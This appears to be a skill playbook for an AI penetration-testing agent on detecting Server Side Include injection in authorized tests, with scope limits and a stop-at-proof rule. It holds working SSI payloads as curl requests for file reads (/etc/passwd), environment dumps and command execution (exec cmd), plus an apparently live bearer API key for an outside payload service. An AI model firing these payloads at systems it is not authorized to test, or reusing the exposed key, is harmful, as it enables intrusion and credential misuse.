---
name: server-side-include
description: "Detect Server Side Include (SSI) injection allowing command execution, file inclusion, and information disclosure via SSI directives in user-controlled input."
---

## When to use

Use after loading the owning family playbook: [injection and SSRF family](../../injection-ssrf/SKILL.md).
Apply when the target uses Apache with SSI enabled (.shtml, .shtm, .stm extensions or XBitHack).
Use when user input is reflected in HTML pages that may be SSI-processed.
Target comment fields, profile pages, error pages, and any reflected input rendered server-side.
Do not use when the server is confirmed to not process SSI directives (nginx default, IIS without SSI).

## Inputs

- Authorization record naming target, environment, accounts, and test window.
- Identified web server (Apache httpd with mod_include, IIS with SSI, nginx with ssi on).
- Endpoint inventory of reflected-input pages (.shtml or dynamic pages with SSI).
- Baseline request and response for normal input.
- An owned account for authenticated tests.
- Evidence storage with redaction rules.
- File extensions served with SSI processing enabled.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, pull real-world SSI injection techniques:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/find_payloads" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"topic":"Server Side Include Injection","limit":4}'
```

## Procedure

1. **Identify SSI-enabled pages.** Look for .shtml, .shtm, .stm extensions or SSI directives in page source.
2. **Check server headers.** Confirm Apache with mod_include or IIS with SSI from Server header.
3. **Test echo directive.** Inject `<!--#echo var="DOCUMENT_ROOT" -->` and check for server path in response.
4. **Test date directive.** Inject `<!--#echo var="DATE_LOCAL" -->` and check for server time.
5. **Test printenv directive.** Inject `<!--#printenv -->` to dump all server environment variables.
6. **Test include virtual.** Inject `<!--#include virtual="/etc/passwd" -->` for file inclusion.
7. **Test include file.** Inject `<!--#include file="config.php" -->` for local file read.
8. **Test exec cmd.** Inject `<!--#exec cmd="id" -->` for command execution.
9. **Test exec cgi.** Inject `<!--#exec cgi="/cgi-bin/test.cgi" -->` for CGI execution.
10. **Test encoded payloads.** URL-encode the SSI directives to bypass input filters.
11. **Test in different contexts.** Try SSI in GET parameters, POST body, headers (Referer, User-Agent).
12. **Run negative control.** Send normal input without SSI directives and confirm no execution.
13. **Assess impact.** Classify as information disclosure (echo/printenv), file read (include), or RCE (exec).
14. **Stop at proof.** Confirm one directive executes; do not escalate beyond proof.
15. **Hand off.** Return to parent family, then to triage-validation.

## Example Requests

All requests MUST go through the recording proxy for evidence capture.

### Echo directive — DOCUMENT_ROOT

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://TARGET/search?q=%3C%21--%23echo+var%3D%22DOCUMENT_ROOT%22+--%3E"
```

### Echo directive — DATE_LOCAL

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://TARGET/search?q=%3C%21--%23echo+var%3D%22DATE_LOCAL%22+--%3E"
```

### Include virtual — /etc/passwd

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/x-www-form-urlencoded" \
  -d 'comment=%3C%21--%23include+virtual%3D%22%2Fetc%2Fpasswd%22+--%3E' \
  "https://TARGET/api/comment"
```

### Exec cmd — command execution

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"name":"<!--#exec cmd=\"id\" -->"}' \
  "https://TARGET/api/profile"
```

### Printenv — environment dump

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://TARGET/page?title=%3C%21--%23printenv+--%3E"
```

## Evidence requirements

- Baseline response without SSI directives.
- Response containing executed SSI output (server path, date, env vars, file content, or command output).
- Negative control confirming the response difference is SSI-specific.
- The specific directive and injection point.
- Impact classification (info disclosure, file read, or RCE).

## Outputs and hand-off

Produce a finding note with:
- The vulnerable parameter and endpoint.
- The SSI directive that executed successfully.
- Server-side output proving execution.
- Impact classification and negative control.

Return to the owning [injection and SSRF family](../../injection-ssrf/SKILL.md), then always hand off to [triage validation](../../triage-validation/SKILL.md). Do not expand into persistent backdoors or lateral movement.

## References

- OWASP Web Security Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- OWASP SSI Injection: https://owasp.org/www-community/attacks/Server-Side_Includes_(SSI)_Injection
- PortSwigger Web Security Academy: https://portswigger.net/web-security
